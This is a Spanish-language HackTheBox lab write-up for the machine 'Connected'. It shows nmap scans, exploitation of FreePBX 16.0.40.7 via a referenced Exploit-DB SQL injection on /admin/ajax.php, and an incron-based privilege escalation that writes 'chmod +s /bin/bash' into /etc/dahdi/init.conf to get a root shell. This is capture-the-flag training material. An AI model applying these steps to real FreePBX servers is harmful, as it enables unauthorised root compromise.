# Connected - HackTheBox

## Reconocimiento

```bash
sudo nmap -p- --open -sS --min-rate 5000 -Pn -vvv -n 10.129.3.184 -oG allPorts

PORT    STATE SERVICE REASON
22/tcp  open  ssh     syn-ack ttl 63
80/tcp  open  http    syn-ack ttl 63
443/tcp open  https   syn-ack ttl 63
```

```bash
nmap -sCV -p22,80,443 10.129.3.184

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: Did not follow redirect to http://connected.htb/
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
| http-title: 404 Not Found
|_Requested resource was config.php
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| http-robots.txt: 1 disallowed entry 
|_/
```

Tras investigar un poco, vemos distintas vulnerabilidades de FREEPBX, que en nuestro caso es la versión 16.0.40.7.

## Explotación

https://www.exploit-db.com/exploits/52681

Copiamos el exploit y lo ejecutamos.

En este caso, el exploit ataca con un SQLi el /admin/ajax.php endpoint.

## PrivEsc

Ahora estamos como usuario `asterisk`.

Vemos que en /var/spool/incron hay un archivo llamado `root` 

incrond procesa tablas de sistema en /etc/incron.d/ (sysadmin, local, legacy) como root

En /var/spool/asterisk/sysadmin vemos un archivo dahdi_restart, vemos que hace su binario:

```bash
cat /usr/sbin/sysadmin_dahdi_restart
#!/bin/sh

/etc/init.d/asterisk stop

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```

y en /etc encontramos el directorio dahdi el cual contiene un dichero init.conf.

Se dispara un IN_CLOSE_WRITE y se ejecuta el script de init.conf por sysadmin_dahdi_restart como root.

```bash
echo 'chmod +s /bin/bash' >> /etc/dahdi/init.conf
```

```bash
echo > /var/spool/asterisk/sysadmin/dahdi_restart
```

```bash
[asterisk@connected dahdi]$ /bin/bash -p
bash-4.2# whoami
root
```

Logramos la escalada de privilegios y hemos aprendido la existencia de incron.